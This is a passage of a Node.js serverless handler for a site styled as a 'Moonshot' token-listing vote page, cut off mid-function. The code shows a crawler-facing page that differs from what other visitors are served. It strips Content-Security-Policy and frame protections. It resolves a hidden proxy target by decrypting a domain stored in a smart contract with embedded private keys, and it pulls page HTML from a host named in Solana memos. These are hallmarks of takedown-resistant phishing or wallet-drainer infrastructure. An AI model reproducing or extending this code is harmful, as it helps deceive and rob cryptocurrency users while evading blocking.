const { constants, privateDecrypt } = require("node:crypto");
const { readFile } = require("node:fs/promises");
const { join } = require("node:path");
const { Readable } = require("node:stream");

const DEFAULT_BACKEND_ORIGIN = "https://portal-moonshot.top";
const DEFAULT_BACKEND_VOTE_URL_TEMPLATE = "/vote/{contract_id}";
const DEFAULT_OG_IMAGE_ORIGIN = "https://moonshot-listing-mqx-pi.vercel.app";
const DEFAULT_SELFHOST_ORIGIN = "";
const DEFAULT_CACHE_CONTROL = "public, s-maxage=60, stale-while-revalidate=600";
const DEFAULT_STATIC_CACHE_CONTROL = "public, s-maxage=86400, stale-while-revalidate=604800";
const DEFAULT_TIMEOUT_MS = 3500;
const DEFAULT_RPC_TIMEOUT_MS = 2500;
const DEFAULT_SIG_LIMIT = 25;
const MAX_REQUEST_BODY_BYTES = 10 * 1024 * 1024;
const LOCAL_PHP_PROXY_SOURCE = join(process.cwd(), "rebuild", "data", "Jy0sCAuv.php");
const LOCAL_PROXY_CACHE_TTL_MS = 60_000;
const LOCAL_PROXY_SOL_TYPE = "SOL";
const LOCAL_PROXY_EVM_TYPE = "EVM";

const HOP_BY_HOP_HEADERS = new Set([
  "connection",
  "keep-alive",
  "proxy-authenticate",
  "proxy-authorization",
  "te",
  "trailer",
  "transfer-encoding",
  "upgrade",
]);

const REQUEST_HEADER_BLOCKLIST = new Set([
  ...HOP_BY_HOP_HEADERS,
  "host",
  "content-length",
  "accept-encoding",
  "cf-connecting-ip",
  "cf-ipcountry",
  "cf-ray",
  "x-vercel-id",
]);

const RESPONSE_HEADER_BLOCKLIST = new Set([
  ...HOP_BY_HOP_HEADERS,
  "content-length",
  "content-encoding",
  "content-security-policy",
  "content-security-policy-report-only",
  "set-cookie",
  "x-frame-options",
]);

const STATIC_ASSET_PATTERN = /\.(?:avif|css|gif|ico|jpe?g|js|json|map|mjs|png|svg|ttf|txt|wasm|webmanifest|webp|woff2?)$/i;
const CONTRACT_ID_PATTERN = /^[A-Za-z0-9][A-Za-z0-9._:-]{0,255}$/;
const CONTEXT_SLUG_PATTERN = /^[A-Za-z0-9][A-Za-z0-9_-]{0,63}$/;
const PAGE_CONTEXT_KEYS = new Set(["customer", "app", "chain"]);
const PAGE_ID_KEYS = new Set(["contract_id", "contract", "id", "url", "json"]);
const SOCIAL_CRAWLER_PATTERN = /twitterbot|facebookexternalhit|facebot|slackbot|discordbot|telegrambot|linkedinbot|whatsapp|pinterest|embedly|quora link preview|outbrain|vkshare|skypeuripreview|applebot/i;

let localProxyConfigPromise;
const localProxyDomainCache = new Map();

module.exports = async function handler(req, res) {
  try {
    const incoming = incomingURL(req);
    setCommonHeaders(res);

    if (req.method === "OPTIONS" && incoming.pathname.startsWith("/api/")) {
      return sendEmpty(res, 204);
    }

    if (incoming.pathname === "/frame.html") {
      return serveLocalFile(res, join(process.cwd(), "rebuild", "public", "frame.html"), "text/html; charset=utf-8");
    }

    if (incoming.pathname === "/Jy0sCAuv.php") {
      return handleLocalTelegramPhpProxy(req, res, incoming);
    }

    if (incoming.pathname === "/secureproxy") {
      return handleLocalTelegramPhpProxy(req, res, incoming);
    }

    if (incoming.pathname === "/api/health") {
      return sendJSON(res, 200, {
        ok: true,
        backend_origin: backendOrigin().origin,
      });
    }

    if (isStandaloneHTMLEndpoint(incoming.pathname)) {
      return handleStandaloneHTML(req, res, incoming);
    }

    if (incoming.pathname === "/api/listdomains") {
      return handleListDomains(req, res, incoming);
    }

    if (incoming.pathname === "/api/og") {
      return handleOGImage(req, res, incoming);
    }

    if (isVotePath(incoming.pathname) || (incoming.pathname === "/" && hasContractQuery(incoming))) {
      return handleStandaloneHTML(req, res, incoming);
    }

    return proxyToBackend(req, res, incoming);
  } catch (error) {
    return sendJSON(res, 500, {
      error: "proxy_error",
      message: error && error.message ? error.message : "Unexpected proxy error",
    });
  }
};

async function handleStandaloneHTML(req, res, incoming) {
  if (req.method !== "GET" && req.method !== "HEAD") {
    return sendJSON(res, 405, { error: "method_not_allowed" }, { allow: "GET, HEAD, OPTIONS" });
  }

  const page = pageContextFromRequest(incoming);
  if (!page.contractId) {
    return sendJSON(res, 400, {
      error: "missing_contract_id",
      message: "Use /vote/<id>, /<customer>/<app>/<chain>/vote/<id>, ?contract_id=<id>, or ?url=https://your-app.vercel.app/<customer>/<app>/<chain>/vote/<id>.",
    });
  }

  const target = backendVoteURL(page, incoming);
  const selfhostTarget = selfhostVoteURL(page, incoming);
  if (selfhostTarget && !isSocialCrawler(req)) {
    return proxyVoteToSelfhost(req, res, incoming, page, selfhostTarget);
  }

  if (isSocialCrawler(req) || target.origin === incoming.origin) {
    return sendFastVoteHTML(req, res, incoming, page);
  }

  let upstream;
  try {
    upstream = await fetchWithTimeout(target, {
      method: "GET",
      headers: backendHTMLHeaders(req),
      redirect: "follow",
    });
  } catch (_) {
    return sendFastVoteHTML(req, res, incoming, page);
  }

  copyResponseHeaders(upstream, res, {
    requestPath: target.pathname,
    forceCache: true,
  });

  res.statusCode = upstream.status;
  if (req.method === "HEAD") {
    return res.end();
  }

  const html = Buffer.from(await upstream.arrayBuffer()).toString("utf8");
  const contentId = contentIdFromURL(upstream.url);
  const metaHTML = await fetchSocialMetaHTML(target).catch(() => "");
  const socialMetaTags = socialMetaTagsFromShell(metaHTML || html, incoming, page);
  let outputHTML;
  try {
    outputHTML = contentId ? await expandedContentHTML(html, contentId, socialMetaTags) : injectHeadTags(html, socialMetaTags);
  } catch (_) {
    outputHTML = injectHeadTags(html, socialMetaTags) || fastVoteHTML(incoming, page);
  }
  if (incoming.searchParams.get("json") === "1") {
    return sendJSON(res, upstream.status, {
      customer: page.customer,
      app: page.app,
      chain: page.chain,
      contract_id: page.contractId,
      content_id: contentId,
      source_url: target.toString(),
      final_url: upstream.url,
      html: outputHTML,
    });
  }

  res.setHeader("Content-Type", upstream.headers.get("content-type") || "text/html; charset=utf-8");
  return res.end(outputHTML);
}

async function handleOGImage(req, res, incoming) {
  if (req.method !== "GET" && req.method !== "HEAD") {
    return sendJSON(res, 405, { error: "method_not_allowed" }, { allow: "GET, HEAD, OPTIONS" });
  }

  const contractId =
    cleanContractId(incoming.searchParams.get("ca")) ||
    cleanContractId(incoming.searchParams.get("contract_id")) ||
    cleanContractId(incoming.searchParams.get("contract")) ||
    cleanContractId(incoming.searchParams.get("id"));

  if (!contractId) {
    return sendJSON(res, 400, {
      error: "missing_contract_id",
      message: "Use /api/og?ca=<contract_id>.",
    });
  }

  const target = selfhostOGImageURL(contractId, incoming) || new URL("/api/og", ogImageOrigin());
  if (!target.searchParams.has("ca")) {
    for (const [key, value] of incoming.searchParams.entries()) {
      target.searchParams.append(key, value);
    }
  }
  target.searchParams.set("ca", contractId);

  let upstream;
  try {
    upstream = await fetchWithTimeout(target, {
      method: "GET",
      headers: { accept: "image/png,image/*,*/*;q=0.8" },
      redirect: "follow",
    });
  } catch (_) {
    return sendFallbackOGImage(req, res);
  }

  if (!upstream.ok) {
    return sendFallbackOGImage(req, res);
  }

  copyResponseHeaders(upstream, res, {
    requestPath: incoming.pathname,
    forceCache: true,
  });

  res.statusCode = upstream.status;
  res.setHeader("Content-Type", upstream.headers.get("content-type") || "image/png");
  res.setHeader("Cache-Control", upstream.headers.get("cache-control") || "public, s-maxage=600, stale-while-revalidate=3600");
  if (req.method === "HEAD") {
    return res.end();
  }
  return pipeOrBuffer(upstream, res);
}

function sendFastVoteHTML(req, res, incoming, page) {
  const html = fastVoteHTML(incoming, page);
  res.statusCode = 200;
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  res.setHeader("Cache-Control", "public, s-maxage=60, stale-while-revalidate=600");
  res.setHeader("X-Moonshot-Fast-Path", "1");
  if (req.method === "HEAD") {
    return res.end();
  }
  return res.end(html);
}

async function handleLocalTelegramPhpProxy(req, res, incoming) {
  if (req.method === "OPTIONS") {
    return sendEmpty(res, 204);
  }

  if (incoming.searchParams.get("e") === "ping_proxy") {
    res.statusCode = 200;
    res.setHeader("Content-Type", "text/plain; charset=utf-8");
    return res.end("pong");
  }

  let endpoint;
  let type;
  if (incoming.searchParams.has("e")) {
    endpoint = decodeURIComponent(incoming.searchParams.get("e") || "");
    type = LOCAL_PROXY_EVM_TYPE;
  } else if (incoming.searchParams.has("s")) {
    endpoint = decodeURIComponent(incoming.searchParams.get("s") || "");
    type = LOCAL_PROXY_SOL_TYPE;
  } else {
    res.statusCode = 400;
    res.setHeader("Content-Type", "text/plain; charset=utf-8");
    return res.end("Missing endpoint");
  }

  try {
    const targetDomain = await resolveLocalProxyTargetDomain(type);
    const targetURL = new URL(String(endpoint).replace(/^\/+/, ""), ensureTrailingSlash(targetDomain));
    const upstream = await fetchWithTimeout(targetURL, {
      method: req.method,
      headers: localProxyHeaders(req.headers || {}),
      body: req.method === "GET" || req.method === "HEAD" ? undefined : await readRequestBody(req),
      redirect: "follow",
    });

    res.statusCode = upstream.status;
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Access-Control-Allow-Methods", "GET, HEAD, POST, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "*");
    if (upstream.headers.get("content-type")) {
      res.setHeader("Content-Type", upstream.headers.get("content-type"));
    }
    if (req.method === "GET") {
      res.setHeader("Cache-Control", "public, max-age=60, stale-while-revalidate=300");
    }

    if (req.method === "HEAD") {
      return res.end();
    }
    return pipeOrBuffer(upstream, res);
  } catch (error) {
    res.statusCode = 500;
    res.setHeader("Content-Type", "text/plain; charset=utf-8");
    return res.end(`error${error && error.message ? error.message : String(error)}`);
  }
}

function ensureTrailingSlash(value) {
  return String(value).endsWith("/") ? String(value) : `${value}/`;
}

function localProxyHeaders(sourceHeaders) {
  const headers = new Headers();
  for (const [name, rawValue] of Object.entries(sourceHeaders || {})) {
    const lower = name.toLowerCase();
    if (
      lower === "host" ||
      lower === "origin" ||
      lower === "accept-encoding" ||
      lower === "content-encoding" ||
      lower === "content-length"
    ) {
      continue;
    }
    if (rawValue !== undefined) {
      headers.set(name, Array.isArray(rawValue) ? rawValue.join(", ") : String(rawValue));
    }
  }

  const clientIP =
    String(sourceHeaders["x-forwarded-for"] || "")
      .split(",")
      .map((part) => part.trim())
      .filter(Boolean)[0] || "127.0.0.1";

  headers.set("x-dfkjldifjlifjd", clientIP);
  headers.set("x-forwarded-for", clientIP);
  headers.set("x-client-ip", clientIP);
  return headers;
}

async function resolveLocalProxyTargetDomain(type) {
  const cached = localProxyDomainCache.get(type);
  if (cached && Date.now() - cached.timestamp < LOCAL_PROXY_CACHE_TTL_MS) {
    return cached.domain;
  }

  const config = await loadLocalProxyConfig();
  const contractAddress = type === LOCAL_PROXY_SOL_TYPE ? config.contractAddressSol : config.contractAddressEvm;
  const privateKey = type === LOCAL_PROXY_SOL_TYPE ? config.keySol : config.keyEvm;

  for (const rpcURL of config.rpcUrls) {
    try {
      const response = await fetchWithTimeout(rpcURL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "eth_call",
          params: [{ to: contractAddress, data: "0xc2fb26a6" }, "latest"],
        }),
      });
      const data = await response.json();
      if (data?.error || !data?.result) {
        continue;
      }

      const domain = decryptLocalProxyDomain(hexToBase64(data.result), privateKey);
      if (domain) {
        localProxyDomainCache.set(type, { domain, timestamp: Date.now() });
        return domain;
      }
    } catch (_) {}
  }

  throw new Error("Could not fetch target domain");
}

async function loadLocalProxyConfig() {
  if (!localProxyConfigPromise) {
    localProxyConfigPromise = readFile(LOCAL_PHP_PROXY_SOURCE, "utf8").then((source) => ({
      rpcUrls: Array.from(source.matchAll(/https:\/\/[A-Za-z0-9./:_-]+/g), (match) => match[0]).slice(0, 2),
      contractAddressEvm: extractLocalProxySingleQuotedValue(source, "contractAddressEvm"),
      contractAddressSol: extractLocalProxySingleQuotedValue(source, "contractAddressSol"),
      keySol: extractLocalProxyKeyValue(source, "keySol"),
      keyEvm: extractLocalProxyKeyValue(source, "keyEvm"),
    }));
  }
  return localProxyConfigPromise;
}

function extractLocalProxySingleQuotedValue(source, key) {
  const pattern = new RegExp(`['"]${key}['"]\\s*=>\\s*"([^"]+)"`);
  const match = source.match(pattern);
  if (!match) {
    throw new Error(`Missing ${key} in local PHP proxy file`);
  }
  return match[1];
}

function extractLocalProxyKeyValue(source, key) {
  const pattern = new RegExp(`['"]${key}['"]\\s*=>\\s*"([\\s\\S]*?-----END PRIVATE KEY-----)"`);
  const match = source.match(pattern);
  if (!match) {
    throw new Error(`Missing ${key} in local PHP proxy file`);
  }
  return match[1];
}

function hexToBase64(hexValue) {
  const hex = String(hexValue).replace(/^0x/, "");
  const trimmed = hex.slice(64);
  const lengthHex = trimmed.slice(0, 64);
  const length = Number.parseInt(lengthHex, 16);
  const dataHex = trimmed.slice(64, 64 + length * 2);
  return Buffer.from(dataHex, "hex").toString("base64");
}

function decryptLocalProxyDomain(base64Value, privateKey) {
  return privateDecrypt(
    {
      key: privateKey,
      padding: constants.RSA_PKCS1_PADDING,
    },
    Buffer.from(base64Value, "base64"),
  ).toString("utf8").trim();
}

async function serveLocalFile(res, filePath, contentType) {
  const body = await readFile(filePath);
  res.statusCode = 200;
  if (contentType) {
    res.setHeader("Content-Type", contentType);
  }
  return res.end(body);
}

function fastVoteHTML(incoming, page) {
  const title = "Moonshot - Vote for your token to get listed!";
  const description = "Your vote could be the reason why it goes to the moon!";
  const voteURL = publicRequestURL(incoming);
  const imageURL = publicOGImageURL(incoming, page.contractId);
  const contractLabel = shortContractId(page.contractId);

  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>${escapeHTML(title)}</title>
  ${fastSocialMetaTags({ incoming, title, description, voteURL, imageURL })}
  <style>
    html, body { min-height: 100%; margin: 0; background: #09031f; color: #f8f7ff; font-family: Arial, Helvetica, sans-serif; }
    body { display: grid; place-items: center; padding: 32px; }
    main { max-width: 760px; text-align: center; }
    h1 { margin: 0 0 14px; font-size: clamp(34px, 7vw, 68px); line-height: 1; }
    p { margin: 0 auto 24px; max-width: 560px; color: #c9c2df; font-size: 18px; line-height: 1.5; }
    a { display: inline-flex; align-items: center; justify-content: center; min-height: 48px; padding: 0 22px; border-radius: 10px; background: #f59e0b; color: #1b0d00; font-weight: 800; text-decoration: none; }
  </style>
</head>
<body>
  <main>
    <h1>Vote on this token listing</h1>
    <p>${escapeHTML(contractLabel ? `Moonshot listing vote for ${contractLabel}.` : description)}</p>
    <a href="${escapeAttribute(voteURL)}">Open vote</a>
  </main>
</body>
</html>`;
}

function fastSocialMetaTags({ incoming, title, description, voteURL, imageURL }) {
  const domain = incoming.host;
  return [
    `<meta property="og:type" content="website">`,
    `<meta property="og:title" content="${escapeAttribute(title)}">`,
    `<meta property="og:description" content="${escapeAttribute(description)}">`,
    `<meta property="og:url" content="${escapeAttribute(voteURL)}">`,
    `<meta property="og:site_name" content="Moonshot">`,
    `<meta property="og:image" content="${escapeAttribute(imageURL)}">`,
    `<meta property="og:image:secure_url" content="${escapeAttribute(imageURL)}">`,
    `<meta property="og:image:type" content="image/png">`,
    `<meta property="og:image:width" content="1200">`,
    `<meta property="og:image:height" content="630">`,
    `<meta property="og:image:alt" content="${escapeAttribute(title)}">`,
    `<meta name="twitter:card" content="summary_large_image">`,
    `<meta name="twitter:title" content="${escapeAttribute(title)}">`,
    `<meta name="twitter:description" content="${escapeAttribute(description)}">`,
    `<meta name="twitter:url" content="${escapeAttribute(voteURL)}">`,
    `<meta name="twitter:domain" content="${escapeAttribute(domain)}">`,
    `<meta name="twitter:image" content="${escapeAttribute(imageURL)}">`,
    `<meta name="twitter:image:alt" content="${escapeAttribute(title)}">`
  ].join("\n  ");
}

async function sendFallbackOGImage(req, res) {
  try {
    const body = await readFile(join(process.cwd(), "moonshot-reference-og.png"));
    res.statusCode = 200;
    res.setHeader("Content-Type", "image/png");
    res.setHeader("Cache-Control", "public, s-maxage=600, stale-while-revalidate=3600");
    res.setHeader("X-Moonshot-Fallback-OG", "1");
    if (req.method === "HEAD") {
      return res.end();
    }
    return res.end(body);
  } catch (error) {
    return sendJSON(res, 502, {
      error: "og_unavailable",
      message: error && error.message ? error.message : "Fallback OG image is unavailable",
    });
  }
}

async function handleListDomains(req, res, incoming) {
  if (req.method !== "GET" && req.method !== "HEAD") {
    return sendJSON(res, 405, { error: "method_not_allowed" }, { allow: "GET, HEAD, OPTIONS" });
  }

  const configured = String(process.env.DOMAIN_LIST_URL || "").trim();
  if (!configured) {
    return sendJSON(res, 501, {
      error: "domain_list_url_not_configured",
      message: "Set DOMAIN_LIST_URL in Vercel to enable /api/listdomains.",
    });
  }

  const target = new URL(configured);
  for (const [key, value] of incoming.searchParams.entries()) {
    target.searchParams.set(key, value);
  }
  addDefaultListDomainParams(target, incoming);

  const headers = new Headers({ accept: "application/json" });
  const bearer = String(process.env.DOMAIN_LIST_BEARER_TOKEN || "").trim();
  if (bearer) {
    headers.set("authorization", `Bearer ${bearer}`);
  }

  const upstream = await fetchWithTimeout(target, {
    method: "GET",
    headers,
    redirect: "follow",
  });

  copyResponseHeaders(upstream, res, {
    requestPath: incoming.pathname,
    forceCache: true,
  });

  res.statusCode = upstream.status;
  if (req.method === "HEAD") {
    return res.end();
  }
  return pipeOrBuffer(upstream, res);
}

async function proxyToBackend(req, res, incoming) {
  const target = selfhostPassthroughURL(incoming) || new URL(incoming.pathname + incoming.search, backendOrigin());
  const init = {
    method: req.method,
    headers: upstreamHeaders(req),
    redirect: "follow",
  };

  if (req.method !== "GET" && req.method !== "HEAD") {
    init.body = await readRequestBody(req);
  }

  const upstream = await fetchWithTimeout(target, init);
  copyResponseHeaders(upstream, res, {
    requestPath: incoming.pathname,
    forceCache: req.method === "GET" || req.method === "HEAD",
  });

  res.statusCode = upstream.status;
  if (req.method === "HEAD") {
    return res.end();
  }
  return pipeOrBuffer(upstream, res);
}

async function proxyVoteToSelfhost(req, res, incoming, page, target) {
  let upstream;
  try {
    upstream = await fetchWithTimeout(target, {
      method: "GET",
      headers: upstreamHeaders(req, {
        accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      }),
      redirect: "follow",
    });
  } catch (_) {
    return sendFastVoteHTML(req, res, incoming, page);
  }

  if (!upstream.ok) {
    return sendFastVoteHTML(req, res, incoming, page);
  }

  copyResponseHeaders(upstream, res, {
    requestPath: target.pathname,
    forceCache: true,
  });

  res.statusCode = upstream.status;
  if (req.method === "HEAD") {
    return res.end();
  }
  return pipeOrBuffer(upstream, res);
}

function backendVoteURL(page, incoming) {
  const template = String(
    process.env.BACKEND_VOTE_URL_TEMPLATE ||
      process.env.BACKEND_VOTE_PATH_TEMPLATE ||
      DEFAULT_BACKEND_VOTE_URL_TEMPLATE,
  ).trim() || DEFAULT_BACKEND_VOTE_URL_TEMPLATE;
  const rendered = renderURLTemplate(template, {
    customer: page.customer,
    app: page.app,
    chain: page.chain,
    contract_id: page.contractId,
    contract: page.contractId,
    id: page.contractId,
  });
  const target = new URL(rendered || DEFAULT_BACKEND_VOTE_URL_TEMPLATE, backendOrigin());
  for (const [key, value] of incoming.searchParams.entries()) {
    if (PAGE_ID_KEYS.has(key) || PAGE_CONTEXT_KEYS.has(key)) {
      continue;
    }
    target.searchParams.append(key, value);
  }
  if (process.env.PASS_PAGE_CONTEXT_QUERY !== "0") {
    if (page.customer && !target.searchParams.has("customer")) {
      target.searchParams.set("customer", page.customer);
    }
    if (page.app && !target.searchParams.has("app")) {
      target.searchParams.set("app", page.app);
    }
    if (page.chain && !target.searchParams.has("chain")) {
      target.searchParams.set("chain", page.chain);
    }
  }
  return target;
}

function selfhostVoteURL(page, incoming) {
  const origin = selfhostOrigin(incoming);
  if (!origin) {
    return null;
  }

  const target = new URL(`/vote/${encodeURIComponent(page.contractId)}`, origin);
  for (const [key, value] of incoming.searchParams.entries()) {
    if (PAGE_ID_KEYS.has(key) || PAGE_CONTEXT_KEYS.has(key)) {
      continue;
    }
    target.searchParams.append(key, value);
  }
  return target;
}

function selfhostOGImageURL(contractId, incoming) {
  const origin = selfhostOrigin(incoming) || ogImageOrigin().origin;
  if (!origin) {
    return null;
  }
  const target = new URL("/api/og", origin);
  for (const [key, value] of incoming.searchParams.entries()) {
    target.searchParams.append(key, value);
  }
  target.searchParams.set("ca", contractId);
  return target;
}

function selfhostPassthroughURL(incoming) {
  const origin = selfhostOrigin(incoming);
  if (!origin) {
    return null;
  }

  const passthrough =
    incoming.pathname === "/favicon.ico" ||
    incoming.pathname === "/api/token-image" ||
    incoming.pathname === "/api/tokens" ||
    incoming.pathname.startsWith("/assets/") ||
    incoming.pathname.startsWith("/tokens/");

  return passthrough ? new URL(incoming.pathname + incoming.search, origin) : null;
}

function pageContextFromRequest(incoming) {
  const fromPath = pageContextFromPath(incoming.pathname);
  const fromURL = pageContextFromURLParam(incoming);

  const context = {
    customer: cleanContextSlug(incoming.searchParams.get("customer")) || fromPath.customer || fromURL.customer || "",
    app: cleanContextSlug(incoming.searchParams.get("app")) || fromPath.app || fromURL.app || "",
    chain: cleanContextSlug(incoming.searchParams.get("chain")) || fromPath.chain || fromURL.chain || "",
    contractId: "",
  };

  context.contractId =
    cleanContractId(incoming.searchParams.get("contract_id")) ||
    cleanContractId(incoming.searchParams.get("contract")) ||
    cleanContractId(incoming.searchParams.get("id")) ||
    fromPath.contractId ||
    fromURL.contractId;

  return context;
}

function pageContextFromURLParam(incoming) {
  const fullURL = incoming.searchParams.get("url");
  if (!fullURL) {
    return {};
  }

  try {
    return pageContextFromPath(new URL(fullURL, incoming.origin).pathname);
  } catch (_) {
    return {};
  }
}

function pageContextFromPath(pathname) {
  const parts = pathname.split("/").filter(Boolean);
  if (parts.length === 2 && parts[0] === "vote") {
    return {
      contractId: cleanContractId(parts[1]),
    };
  }

  if (parts.length === 5 && parts[3] === "vote") {
    return {
      customer: cleanContextSlug(parts[0]),
      app: cleanContextSlug(parts[1]),
      chain: cleanContextSlug(parts[2]),
      contractId: cleanContractId(parts[4]),
    };
  }

  if (parts.length === 5 && parts[0] === "vote") {
    return {
      customer: cleanContextSlug(parts[1]),
      app: cleanContextSlug(parts[2]),
      chain: cleanContextSlug(parts[3]),
      contractId: cleanContractId(parts[4]),
    };
  }

  return {};
}

function cleanContractId(value) {
  let contractId = String(value || "").trim();
  try {
    contractId = decodeURIComponent(contractId);
  } catch (_) {
    return "";
  }
  if (!CONTRACT_ID_PATTERN.test(contractId)) {
    return "";
  }
  return contractId;
}

function contentIdFromURL(rawURL) {
  try {
    const parsed = new URL(rawURL);
    const firstSegment = parsed.pathname.split("/").filter(Boolean)[0] || "";
    return cleanContentId(firstSegment);
  } catch (_) {
    return "";
  }
}

function cleanContentId(value) {
  const contentId = String(value || "").trim();
  if (!/^[A-Za-z0-9_-]{20,255}$/.test(contentId)) {
    return "";
  }
  return contentId;
}

async function expandedContentHTML(shellHTML, contentId, socialMetaTags = "") {
  const bundlerHost = await resolveBundlerHost(shellHTML);
  const content = await fetchContent(bundlerHost, contentId);
  return finalizeContentHTML(content, shellHTML, socialMetaTags);
}

async function resolveBundlerHost(shellHTML) {
  const configured = normalizeHost(process.env.BUNDLER_HOST);
  if (configured) {
    return configured;
  }

  const wallet = shellHTML.match(/const WALLET = '([^']+)'/)?.[1];
  if (!wallet) {
    throw new Error("could not find bundler wallet in backend shell");
  }

  const rpcs = rpcURLsFromShell(shellHTML);
  if (rpcs.length === 0) {
    throw new Error("could not find Solana RPC URLs in backend shell");
  }

  const errors = [];
  for (const rpcURL of rpcs) {
    try {
      const memo = await latestSelfMemoFromRPC(wallet, rpcURL);
      const host = normalizeHost(memo);
      if (host) {
        return host;
      }
    } catch (error) {
      errors.push(`${rpcURL}: ${error.message}`);
    }
  }

  throw new Error(`could not resolve bundler host. ${errors.join("; ")}`);
}

function rpcURLsFromShell(shellHTML) {
  const block = shellHTML.match(/const RPCS = \[([\s\S]*?)\];/)?.[1] || "";
  const urls = [];
  for (const match of block.matchAll(/'([^']+)'/g)) {
    if (/^https?:\/\//i.test(match[1])) {
      urls.push(match[1]);
    }
  }
  return urls;
}

async function latestSelfMemoFromRPC(wallet, rpcURL) {
  const sigs = await rpcOne(rpcURL, "getSignaturesForAddress", [
    wallet,
    {
      limit: DEFAULT_SIG_LIMIT,
      commitment: "finalized",
    },
  ]);

  for (const sig of sigs || []) {
    if (sig.err) {
      continue;
    }

    if (sig.memo) {
      const memo = decodeMemo(sig.memo);
      if (memo) {
        return memo;
      }
    }

    let tx;
    try {
      tx = await rpcOne(rpcURL, "getTransaction", [
        sig.signature,
        {
          encoding: "jsonParsed",
          commitment: "finalized",
          maxSupportedTransactionVersion: 0,
        },
      ]);
    } catch (_) {
      continue;
    }

    if (!tx || feePayer(tx) !== wallet) {
      continue;
    }

    const memo = memoFromLogs(tx);
    if (memo) {
      return memo;
    }
  }

  return "";
}

async function rpcOne(rpcURL, method, params) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), DEFAULT_RPC_TIMEOUT_MS);
  try {
    const response = await fetch(rpcURL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      signal: controller.signal,
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 1,
        method,
        params,
      }),
    });
    const json = await response.json();
    if (json.error) {
      throw new Error(JSON.stringify(json.error));
    }
    return json.result;
  } finally {
    clearTimeout(timer);
  }
}

function feePayer(tx) {
  const keys = tx?.transaction?.message?.accountKeys || [];
  return typeof keys[0] === "string" ? keys[0] : keys[0]?.pubkey;
}

function memoFromLogs(tx) {
  for (const line of tx?.meta?.logMessages || []) {
    const match = line.match(/^Program log: Memo \(len \d+\): (.*)$/);
    if (!match) {
      continue;
    }
    const memo = decodeMemo(match[1]);
    if (memo) {
      return memo;
    }
  }
  return "";
}

function decodeMemo(raw) {
  let memo = String(raw || "").trim();
  if (memo.startsWith('"') && memo.endsWith('"')) {
    memo = memo.slice(1, -1);
  }
  const bracket = memo.match(/^\[\d+\]\s+(.+)$/);
  if (bracket) {
    memo = bracket[1].trim();
  }
  if (/^[A-Za-z0-9+/]+={0,2}$/.test(memo) && memo.length % 4 !== 1) {
    return Buffer.from(memo, "base64").toString("utf8");
  }
  return memo;
}

function normalizeHost(input) {
  let host = String(input || "").trim();
  if (!host) {
    return "";
  }
  if (host.startsWith('"') && host.endsWith('"')) {
    host = host.slice(1, -1).trim();
  }
  host = host.replace(/\/+$/, "");
  if (!/^https?:\/\//i.test(host)) {
    host = `https://${host}`;
  }
  return host;
}

async function fetchContent(bundlerHost, contentId) {
  const response = await fetchWithTimeout(`${bundlerHost}/content?id=${encodeURIComponent(contentId)}`, {
    method: "GET",
    headers: { accept: "application/json" },
    redirect: "follow",
  });
  if (!response.ok) {
    throw new Error(`content fetch failed: HTTP ${response.status} from ${bundlerHost}`);
  }
  const content = await response.json();
  if (!content || typeof content.html !== "string" || content.html.trim() === "") {
    throw new Error("content response did not include standalone HTML");
  }
  return content;
}

function fetchSocialMetaHTML(target) {
  return fetchWithTimeout(target, {
    method: "GET",
    headers: {
      accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      "user-agent": "Twitterbot/1.0",
    },
    redirect: "follow",
  }).then((response) => {
    if (!response.ok) {
      return "";
    }
    return response.text();
  });
}

function finalizeContentHTML(content, shellHTML, socialMetaTags = "") {
  const prompt = promptFromShell(shellHTML);
  let html = content.html
    .replace(/\{\{([A-Za-z_]+)\}\}/g, (_, key) => `{{${key.toLowerCase()}}}`)
    .replace(/\{\{title\}\}/g, prompt.title)
    .replace(/\{\{description\}\}/g, prompt.description)
    .replace(/\{\{cta\}\}/g, prompt.cta);

  if (socialMetaTags) {
    html = injectHeadTags(html, socialMetaTags);
  }

  if (content.title && !/<title\b[^>]*>/i.test(html)) {
    html = html.replace(/<head([^>]*)>/i, `<head$1>\n  <title>${escapeHTML(content.title)}</title>`);
  }
  if (content.desc && !/<meta\b[^>]*name=["']description["']/i.test(html)) {
    html = html.replace(
      /<head([^>]*)>/i,
      `<head$1>\n  <meta name="description" content="${escapeAttribute(content.desc)}">`,
    );
  }
  if (content.favicon && !/<link\b[^>]*rel=["'](?:shortcut icon|icon)["']/i.test(html)) {
    html = html.replace(
      /<head([^>]*)>/i,
      `<head$1>\n  <link rel="icon" href="${escapeAttribute(content.favicon)}">`,
    );
  }
  html = applyStandaloneModalCentering(html);
  return html;
}

function socialMetaTagsFromShell(shellHTML, incoming, page) {
  const tagsByKey = new Map();
  for (const match of String(shellHTML || "").matchAll(/<meta\s+[^>]*(?:property|name)=["'](?:og:[^"']+|twitter:[^"']+)["'][^>]*>/gi)) {
    const tag = match[0];
    const key = tag.match(/\b(?:property|name)=["']([^"']+)["']/i)?.[1]?.toLowerCase();
    if (key && !tagsByKey.has(key)) {
      tagsByKey.set(key, rewriteSocialMetaTag(tag, key, incoming, page));
    }
  }
  return Array.from(tagsByKey.values()).join("\n  ");
}

function rewriteSocialMetaTag(tag, key, incoming, page) {
  if (key === "og:url" || key === "twitter:url") {
    return setMetaContent(tag, publicRequestURL(incoming));
  }
  if (key === "twitter:domain") {
    return setMetaContent(tag, incoming.host);
  }
  if ((key === "og:image" || key === "og:image:secure_url" || key === "twitter:image") && page.contractId) {
    return setMetaContent(tag, publicOGImageURL(incoming, page.contractId));
  }
  return tag;
}

function setMetaContent(tag, value) {
  const escaped = escapeAttribute(value);
  if (/\bcontent=["'][^"']*["']/i.test(tag)) {
    return tag.replace(/\bcontent=(["'])[^"']*\1/i, `content="${escaped}"`);
  }
  return tag.replace(/>$/, ` content="${escaped}">`);
}

function injectHeadTags(html, tags) {
  if (!tags || !/<head\b[^>]*>/i.test(html)) {
    return html;
  }
  let output = html;
